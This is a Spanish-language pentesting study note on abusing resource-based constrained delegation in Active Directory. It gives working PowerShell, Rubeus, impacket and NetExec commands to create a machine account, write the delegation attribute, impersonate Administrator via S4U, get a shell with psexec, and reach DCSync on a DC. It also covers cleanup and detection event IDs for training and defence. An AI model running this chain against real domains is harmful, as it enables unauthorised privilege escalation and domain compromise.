---
tags:
  - Active-Directory
  - Windows
  - Linux
  - Pentesting/Post-Explotacion
Descripción: "RBCD convierte un GenericWrite sobre un equipo en Domain Admin local: creas una cuenta de máquina, la autorizas a delegar y suplantas a Administrator vía S4U"
Fecha de actualización: 2026-12-26
Nota previa: "[[36 - Delegación restringida (constrained)]]"
Nota siguiente: "[[38 - Detección y OPSEC de delegación]]"
Area: "[[AD Delegación de Kerberos.base|Delegación de Kerberos]]"
---

<mark style="background: #ADCCFFA6;">La delegación basada en recursos (RBCD) invierte quién decide la delegación: la configura el **recurso de destino**, no el servidor que delega</mark>. El objetivo dice, en su atributo `msDS-AllowedToActOnBehalfOfOtherIdentity`, qué cuentas pueden actuar en su nombre. Eso la vuelve la variante más abusada con diferencia: no hace falta ser Domain Admin para configurarla, basta con poder **escribir ese atributo** sobre un objeto equipo — un permiso (`GenericWrite`, `GenericAll`, `WriteProperty`) mucho más común que los de las otras dos.

> [!tip]+ La invocación real
> `Powermad` paso a paso, y por qué la cuenta que creas no la puedes borrar tú: [[67b - Arsenal AD - las invocaciones que importan]].

> [!tip]+ El lienzo de delegación
> La cadena de cuatro pasos y las salidas cuando no hay cuota: [[Delegación de Kerberos - qué tienes y qué haces.excalidraw|ver el árbol]].

# La cadena completa

El ataque canónico convierte <mark style="background: #FFB86CA6;">un `GenericWrite` sobre un equipo en ejecución como `SYSTEM`/`Administrator` en ese equipo</mark>:

```mermaid
flowchart TD
    A[Tienes GenericWrite sobre TARGET$] --> B[1. Creas una cuenta de máquina EVILPC$ que controlas]
    B --> C["2. Escribes en TARGET: 'EVILPC$ puede actuar en mi nombre'<br/>(msDS-AllowedToActOnBehalfOfOtherIdentity)"]
    C --> D["3. Con la clave de EVILPC$: S4U2Self + S4U2Proxy<br/>→ ticket de Administrator hacia TARGET"]
    D --> E[Acceso a TARGET como Administrator]
```

Las tres piezas: una **cuenta de máquina que controlas** (para tener una clave con la que ejecutar S4U), **escribir el atributo** del objetivo (el permiso que ya tienes), y **S4U** (como en la constrained, pero aquí tu cuenta de máquina es la "delegadora").

## Paso 1: crear la cuenta de máquina

Cualquier usuario del dominio puede crear hasta <mark style="background: #FFB8EBA6;">`ms-DS-MachineAccountQuota = 10` cuentas de equipo por defecto</mark>. Esa cuota, pensada para que la gente una sus portátiles al dominio, es la que regala el paso 1.

```powershell
# Windows — Powermad
New-MachineAccount -MachineAccount EVILPC -Password $(ConvertTo-SecureString 'Winter2026!' -AsPlainText -Force)
```

```shell-session
# Linux — impacket
$ impacket-addcomputer -computer-name 'EVILPC$' -computer-pass 'Winter2026!' -dc-ip 172.16.5.5 inlanefreight.local/forend:Klmcargo2
```

## Paso 2: escribir el atributo en el objetivo

```powershell
# Windows — PowerView (resuelve el SD automáticamente)
Set-DomainRBCD -Identity TARGET$ -DelegateFrom EVILPC$
```

```shell-session
# Linux — impacket rbcd.py
$ impacket-rbcd -delegate-from 'EVILPC$' -delegate-to 'TARGET$' -action write -dc-ip 172.16.5.5 inlanefreight.local/forend:Klmcargo2
```

## Paso 3: S4U para suplantar al admin

```powershell
# Windows — Rubeus (deriva el hash de la contraseña y hace S4U completo)
.\Rubeus.exe hash /password:Winter2026! /user:EVILPC$ /domain:inlanefreight.local
.\Rubeus.exe s4u /user:EVILPC$ /rc4:<hash> /impersonateuser:Administrator /msdsspn:cifs/TARGET.inlanefreight.local /ptt
```

```shell-session
# Linux — impacket getST
$ impacket-getST -spn cifs/TARGET.inlanefreight.local -impersonate Administrator -dc-ip 172.16.5.5 'inlanefreight.local/EVILPC$:Winter2026!'
$ KRB5CCNAME=Administrator.ccache impacket-psexec -k -no-pass TARGET.inlanefreight.local
```

<mark style="background: #FF5582A6;">Y como en la constrained, el `/altservice` aplica</mark>: si el objetivo es un DC, pide `cifs/DC01` y reescribe a `ldap/DC01` para DCSync. El truco del *alternate service name* ([[36 - Delegación restringida (constrained)]]) convierte el RBCD sobre un DC en compromiso de dominio.

# Por qué RBCD funciona donde la constrained no

Las tres variantes usan S4U, pero RBCD tiene dos ventajas que explican por qué es la que se usa:

| | Constrained clásica | **RBCD** |
| --- | --- | --- |
| Quién la configura | Un `Domain Admin`, en la cuenta que delega | <mark style="background: #8000E1A6;">El recurso de destino — es decir, tú, si puedes escribirlo</mark> |
| Atributo | `msDS-AllowedToDelegateTo` (saliente) | `msDS-AllowedToActOnBehalfOfOtherIdentity` (entrante) |
| Flag en la cuenta delegadora | Necesita `TRUSTED_TO_AUTH_FOR_DELEGATION` para la transición de protocolo | **No lo necesita** |
| Alcance de la escritura | Toca una cuenta privilegiada | Toca solo el objeto que ya controlas |

<mark style="background: #FFB86CA6;">La clave es la tercera fila</mark>: en la constrained sin transición de protocolo necesitas que alguien te traiga un ticket *forwardable*, lo que obliga a coaccionar a la víctima o a tirar de Bronze Bit ([[36 - Delegación restringida (constrained)]]). Con RBCD no hay ese requisito previo: controlas la clave de la cuenta delegadora porque tú la creaste, y eso basta para completar S4U2Self + S4U2Proxy sin que nadie más intervenga.

> [!info]+ Sobre la base de esta afirmación
> La asimetría de requisitos entre ambas variantes la documentó Elad Shamir en [«Wagging the Dog»](https://shenaniganslabs.io/2019/01/28/Wagging-the-Dog.html) (2019), que es el trabajo que destapó el vector. <mark style="background: #FFB8EBA6;">No he podido citar aquí la redacción exacta de [MS-SFU](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/3bff5864-8135-400e-bdd9-33b552051d94)</mark> —el spec solo se publica entero en PDF y sus secciones no son accesibles por URL—, así que trátalo como hallazgo de investigación bien asentado y reproducido durante años, no como cita del protocolo.

# Comprueba antes de disparar

Dos verificaciones de 30 segundos que evitan quemar el intento:

```shell-session
$ nxc ldap 172.16.5.5 -u forend -p 'Klmcargo2' -M maq
$ nxc ldap 172.16.5.5 -u forend -p 'Klmcargo2' \
      --query '(&(objectClass=user)(userAccountControl:1.2.840.113556.1.4.803:=1048576))' 'sAMAccountName'
```

1. **¿Hay cuota?** El módulo `maq` de NetExec lee `ms-DS-MachineAccountQuota` ([[04 - Módulos y la base de datos de NetExec]]). Si es 0, salta al apartado siguiente antes de intentar crear nada.
2. **¿A quién puedes suplantar?** La segunda consulta lista las cuentas con `NOT_DELEGATED` (`0x100000`), es decir, las marcadas *sensitive and cannot be delegated*. <mark style="background: #FF5582A6;">Súmales los miembros de `Protected Users`</mark> (grupo `525`): ninguno de los dos conjuntos es suplantable por delegación, y el intento rechazado es en sí una alerta ([[64 - Hardening de Active Directory]]). Elige un administrador que esté fuera de ambas listas — que un entorno tenga el grupo creado pero casi vacío es lo habitual.

# Cuándo no hay cuota (y otras vías)

Si `MachineAccountQuota = 0` (hardening recomendado) no puedes crear la cuenta de máquina en el paso 1. Alternativas: usar una cuenta de máquina **que ya controles**, o cualquier cuenta con un SPN (la delegadora no tiene que ser un equipo, solo tener un SPN para que S4U funcione). Un spray o un kerberoasting previos pueden darte esa cuenta.

> [!info]+ El combo con el relay a LDAP (2026)
> RBCD se dispara también **sin** tener `GenericWrite` previo: si puedes **relayar** una autenticación a LDAP (coerción + NTLM relay), escribes tú el `msDS-AllowedToActOnBehalfOfOtherIdentity` sobre el objetivo relayado. `CVE-2026-70229` reabrió el relay a LDAP incluso con *signing*+CBT exigidos (ver [[49 - Vulnerabilidades bleeding-edge]] y [[19 - Detección y evasión de la enumeración LDAP]]) — justamente para escribir este atributo. RBCD es, hoy, el destino favorito del relay a LDAP.

> [!warning]+ Limpieza obligatoria
> Deja el objetivo como estaba: borra el atributo y, si procede, la cuenta de máquina que creaste.
> ```powershell
> Set-DomainObject TARGET$ -Clear 'msds-allowedtoactonbehalfofotheridentity'
> ```
> ```shell-session
> $ impacket-rbcd -delegate-to 'TARGET$' -action remove -delegate-from 'EVILPC$' ...
> ```
> No hacerlo deja una puerta trasera de delegación y evidencia.

> [!warning]+ Detección y OPSEC
> Los indicadores de alta fidelidad: <mark style="background: #FFB86CA6;">`4741` (cuenta de equipo creada)</mark> por un usuario normal —anómalo—, y `5136` (objeto modificado) sobre `msDS-AllowedToActOnBehalfOfOtherIdentity`. Luego el patrón S4U en los `4769`. `Microsoft Defender for Identity` correla la creación de la cuenta con el abuso. Si la cuota es 0, el `4741` desaparece pero el `5136` sigue. Opsec a fondo en [[38 - Detección y OPSEC de delegación]].
>
> Fuentes: [Netwrix — RBCD abuse](https://netwrix.com/en/resources/blog/resource-based-constrained-delegation-abuse/), [Elad Shamir — "Wagging the Dog"](https://shenaniganslabs.io/2019/01/28/Wagging-the-Dog.html), [impacket rbcd.py](https://github.com/fortra/impacket). Permisos de escritura en [[32 - Tácticas de abuso de ACLs]].
